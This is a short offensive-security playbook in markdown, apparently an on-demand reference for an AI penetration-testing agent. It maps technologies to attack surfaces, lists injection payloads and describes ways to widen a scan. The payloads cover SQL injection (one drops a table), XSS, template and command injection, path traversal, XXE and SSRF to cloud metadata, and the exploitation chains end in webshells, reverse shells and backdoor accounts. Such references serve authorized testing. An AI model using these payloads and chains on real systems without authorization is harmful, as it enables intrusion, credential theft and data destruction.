# ATTACK PLAYBOOK (on-demand reference)

Read only when a task needs payloads, chain patterns, or surface expansion. This file is
not part of the always-on prompt; the shared rules stay in `cyberstrike-prompt.md`.

## Tech fingerprint -> attack surface

- Laravel -> .env, debug mode, /_ignition, .git, storage/
- WordPress -> wpscan, xmlrpc, /wp-json
- Node/Express -> prototype pollution, SSRF, JWT handling
- Spring Boot -> /actuator/*, SpEL, Log4Shell-era dependencies
- Django -> DEBUG=True, template injection
- GraphQL -> introspection, batching, object-level authorization
- PHP -> LFI wrappers, unserialize
- Routers / APs -> default and vendor credentials, config backups, CGI, firmware CVEs
- Cloud -> SSRF to 169.254.169.254, IAM abuse

## Injection payloads

- SQLi: `' OR 1=1--`, `'; DROP TABLE users--`, `' UNION SELECT null,null--`
- XSS: `<script>alert(1)</script>`, `<img src=x onerror=alert(1)>`, `javascript:alert(1)`
- SSTI: `{{7*7}}`, `${7*7}`, `<%= 7*7 %>`, `{{config.items()}}`
- Command injection: `; ls`, `| cat /etc/passwd`, `` `id` ``
- Path traversal: `../../../etc/passwd`, `....//....//etc/passwd`
- SSRF: `http://169.254.169.254/latest/meta-data/`, `http://localhost:8080/admin`
- XXE: `<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>`
- Deserialization: pickle, Java serialization, PHP unserialize
- JWT: alg:none, weak secret, key confusion

## Chain patterns

- IDOR -> user dump -> crack -> admin -> RCE
- XSS -> cookie exfil -> admin takeover
- SSRF -> 169.254.169.254 -> IAM keys -> cloud pivot
- SQLi -> file write -> webshell -> reverse shell
- JWT none -> admin API -> backdoor user
- LFI -> /proc/self/environ -> RCE
- SSTI -> os.popen -> reverse shell
- Deserialization -> pickle payload -> shell
- XXE -> file read -> SSRF -> internal host

## Surface expansion when a vector returns FINDINGS: NONE

- Network: full 65535 TCP range, UDP top 100, vhosts, subdomain brute force.
- Web: hidden directories, API routes (/api/v1, /api/v2, /graphql, /swagger.json), alternate
  verbs and headers.
- Auth: password reset, OAuth redirects, JWT signatures, CORS configurations.
- Lateral: anonymous LDAP binds, Kerberos pre-auth, SMB shares.
